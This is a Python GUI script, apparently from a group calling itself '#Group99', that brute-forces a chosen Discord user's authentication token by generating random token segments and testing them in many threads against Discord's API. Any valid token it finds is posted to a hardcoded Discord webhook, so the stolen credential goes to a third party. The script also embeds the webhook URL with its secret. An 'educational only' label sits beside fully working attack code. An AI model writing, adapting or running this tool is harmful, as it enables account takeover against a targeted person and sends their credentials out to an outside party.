import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox
import threading
import requests
import base64
import time
import random
import string
import json
import pyperclip  # للتنسيق التلقائي
from concurrent.futures import ThreadPoolExecutor, as_completed

class TokenGuesserTerminal:
    def __init__(self, root):
        self.root = root
        self.root.title("#Group99 Token Guesser Terminal")
        self.root.geometry("1000x750")
        self.root.resizable(True, True)
        self.root.configure(bg="#0a0a0a")  # خلفية داكنة تشبه الطرفية

        self.stop_flag = False
        self.found_token = None
        self.webhook_url = "https://discord.com/api/webhooks/1486062791809831124/WENeOeBDUMKXo-6ax9Tvru67WCDV_b5DrahlIy7fRC_u-5BHPoQYdVlIcIq3YBc6eqwv"

        self.setup_styles()
        self.create_widgets()

    def setup_styles(self):
        style = ttk.Style()
        style.theme_use('clam')
        style.configure("Terminal.TFrame", background="#0a0a0a")
        style.configure("Terminal.TLabel", background="#0a0a0a", foreground="#00ff00", font=("Courier New", 10))
        style.configure("Terminal.TButton", font=("Courier New", 10, "bold"), padding=5, background="#1e3a1e", foreground="#00ff00")
        style.map("Terminal.TButton", background=[("active", "#2a5a2a")])
        style.configure("Accent.TButton", font=("Courier New", 10, "bold"), padding=5, background="#0a5a0a", foreground="#ffffff")
        style.map("Accent.TButton", background=[("active", "#1e7a1e")])

    def create_widgets(self):
        # إطار العنوان
        title_frame = tk.Frame(self.root, bg="#0a0a0a", height=50)
        title_frame.pack(fill="x")
        tk.Label(title_frame, text="#Group99 Token Guesser Terminal", font=("Courier New", 16, "bold"), bg="#0a0a0a", fg="#00ff00").pack(pady=10)

        # الإطار الرئيسي
        main_frame = ttk.Frame(self.root, style="Terminal.TFrame")
        main_frame.pack(fill="both", expand=True, padx=10, pady=5)

        # حقل معرف المستخدم
        input_frame = ttk.Frame(main_frame, style="Terminal.TFrame")
        input_frame.pack(fill="x", pady=5)
        ttk.Label(input_frame, text="Target User ID:", style="Terminal.TLabel").pack(side="left", padx=(0,5))
        self.user_id_entry = ttk.Entry(input_frame, width=40, font=("Courier New", 10))
        self.user_id_entry.pack(side="left", fill="x", expand=True)

        # خيارات
        options_frame = ttk.Frame(main_frame, style="Terminal.TFrame")
        options_frame.pack(fill="x", pady=5)
        ttk.Label(options_frame, text="Threads:", style="Terminal.TLabel").pack(side="left", padx=(0,5))
        self.threads_spin = ttk.Spinbox(options_frame, from_=1, to=20, width=5)
        self.threads_spin.set(10)
        self.threads_spin.pack(side="left", padx=5)
        ttk.Label(options_frame, text="Max attempts (0=∞):", style="Terminal.TLabel").pack(side="left", padx=(5,5))
        self.max_spin = ttk.Spinbox(options_frame, from_=0, to=1000000, width=8)
        self.max_spin.set(0)
        self.max_spin.pack(side="left", padx=5)

        # أزرار التحكم
        btn_frame = ttk.Frame(main_frame, style="Terminal.TFrame")
        btn_frame.pack(pady=5)
        self.start_btn = ttk.Button(btn_frame, text="Start Guessing", command=self.start_guessing, style="Accent.TButton")
        self.start_btn.pack(side="left", padx=5)
        self.stop_btn = ttk.Button(btn_frame, text="Stop", command=self.stop_guessing, style="Terminal.TButton", state="disabled")
        self.stop_btn.pack(side="left", padx=5)
        self.clear_btn = ttk.Button(btn_frame, text="Clear Log", command=self.clear_log, style="Terminal.TButton")
        self.clear_btn.pack(side="left", padx=5)

        # منطقة السجل (محاكاة الطرفية)
        self.terminal = scrolledtext.ScrolledText(main_frame, wrap=tk.WORD, width=100, height=30, bg="#0a0a0a", fg="#00ff00", font=("Courier New", 9), insertbackground="#00ff00")
        self.terminal.pack(pady=10, fill="both", expand=True)
        self.terminal.tag_config("success", foreground="#00ff00", background="#1e3a1e")
        self.terminal.tag_config("error", foreground="#ff4444")
        self.terminal.tag_config("info", foreground="#00aaaa")

        # شريط التقدم
        self.progress = ttk.Progressbar(main_frame, orient="horizontal", length=400, mode="determinate")
        self.progress.pack(pady=5)
        self.status_label = tk.Label(main_frame, text="Ready", bg="#0a0a0a", fg="#00ff00", font=("Courier New", 9))
        self.status_label.pack()

        # رسالة تحذير
        warning = tk.Label(main_frame, text="⚠️ Educational only. Real tokens cannot be brute-forced.", bg="#0a0a0a", fg="#ffaa44", font=("Courier New", 8))
        warning.pack(pady=2)

    def clear_log(self):
        self.terminal.delete(1.0, tk.END)

    def log(self, msg, tag="info"):
        self.terminal.insert(tk.END, msg + "\n", tag)
        self.terminal.see(tk.END)

    def update_status(self, text):
        self.status_label.config(text=text)

    def send_webhook(self, token, user_id):
        """إرسال التوكن المكتشف إلى الويب هوك"""
        content = f"**Token Found!**\nUser ID: {user_id}\nToken: `{token}`"
        try:
            requests.post(self.webhook_url, json={"content": content}, timeout=5)
        except:
            pass

    def copy_to_clipboard(self, token):
        """نسخ التوكن إلى الحافظة"""
        try:
            pyperclip.copy(token)
            self.log(f"✅ Token copied to clipboard!", "success")
        except:
            self.log("❌ Failed to copy to clipboard. Install pyperclip: pip install pyperclip", "error")

    def start_guessing(self):
        user_id = self.user_id_entry.get().strip()
        if not user_id:
            messagebox.showerror("Error", "Please enter a target User ID")
            return
        try:
            max_attempts = int(self.max_spin.get())
        except:
            max_attempts = 0
        threads = int(self.threads_spin.get())

        self.stop_flag = False
        self.found_token = None
        self.start_btn.config(state="disabled")
        self.stop_btn.config(state="normal")
        self.clear_log()
        self.log(f"Starting token guesser for User ID: {user_id}", "info")
        self.log(f"Threads: {threads}, Max attempts: {max_attempts if max_attempts>0 else '∞'}", "info")

        # حساب base64 للجزء الثابت من التوكن
        target_b64 = base64.b64encode(user_id.encode()).decode().rstrip('=')
        self.log(f"Fixed part: {target_b64}", "info")

        # تشغيل خيط التخمين
        self.guess_thread = threading.Thread(target=self._guessing_worker, args=(user_id, target_b64, max_attempts, threads))
        self.guess_thread.daemon = True
        self.guess_thread.start()

    def stop_guessing(self):
        self.stop_flag = True
        self.log("Stopping guesser...", "info")
        self.start_btn.config(state="normal")
        self.stop_btn.config(state="disabled")
        self.update_status("Stopped")

    def _guessing_worker(self, user_id, fixed_part, max_attempts, threads):
        # دالة توليد جزء عشوائي ثانٍ (عادةً 6-8 أحرف)
        def random_part2():
            chars = string.ascii_letters + string.digits + '-_'
            length = random.randint(5, 8)
            return ''.join(random.choices(chars, k=length))

        # دالة توليد جزء عشوائي ثالث (عادةً 27-43 حرفاً)
        def random_part3():
            chars = string.ascii_letters + string.digits + '-_'
            length = random.randint(27, 43)
            return ''.join(random.choices(chars, k=length))

        # دالة اختبار التوكن
        def test_token(token):
            headers = {"Authorization": token}
            try:
                resp = requests.get("https://discord.com/api/v9/users/@me", headers=headers, timeout=3)
                if resp.status_code == 200:
                    data = resp.json()
                    if data.get('id') == user_id:
                        return token, True
                return token, False
            except:
                return token, False

        attempts = 0
        found = False
        self.update_status("Guessing...")

        # إنشاء تجمع خيوط
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = []
            while not self.stop_flag and not found and (max_attempts == 0 or attempts < max_attempts):
                # إرسال دفعة من المهام
                batch_size = threads * 10
                for _ in range(batch_size):
                    if max_attempts > 0 and attempts >= max_attempts:
                        break
                    part2 = random_part2()
                    part3 = random_part3()
                    token = f"{fixed_part}.{part2}.{part3}"
                    attempts += 1
                    futures.append(executor.submit(test_token, token))

                # معالجة النتائج
                for future in as_completed(futures):
                    if found:
                        break
                    token, success = future.result()
                    if success:
                        found = True
                        self.found_token = token
                        self.log(f"✅ TOKEN FOUND: {token}", "success")
                        self.log(f"User ID: {user_id}", "success")
                        self.update_status("Token found!")
                        # نسخ تلقائي
                        self.copy_to_clipboard(token)
                        # إرسال إلى ويب هوك
                        self.send_webhook(token, user_id)
                        self.start_btn.config(state="normal")
                        self.stop_btn.config(state="disabled")
                        break
                    else:
                        # عرض آخر 5 توكنات مختبرة في الطرفية (اختياري)
                        if attempts % 50 == 0:
                            self.log(f"Attempts: {attempts} - Last tested: {token[:40]}...", "info")
                            self.update_status(f"Attempts: {attempts}")
                if found:
                    break
                # إعادة تعيين قائمة المهام
                futures = []
                # تأخير بسيط لتجنب الضغط على API
                time.sleep(0.01)

        if not found and not self.stop_flag:
            self.log(f"Finished {attempts} attempts. No token found.", "info")
            self.update_status("No token found")
        elif self.stop_flag:
            self.log("Guessing stopped.", "info")
        self.start_btn.config(state="normal")
        self.stop_btn.config(state="disabled")

if __name__ == "__main__":
    root = tk.Tk()
    app = TokenGuesserTerminal(root)
    root.mainloop()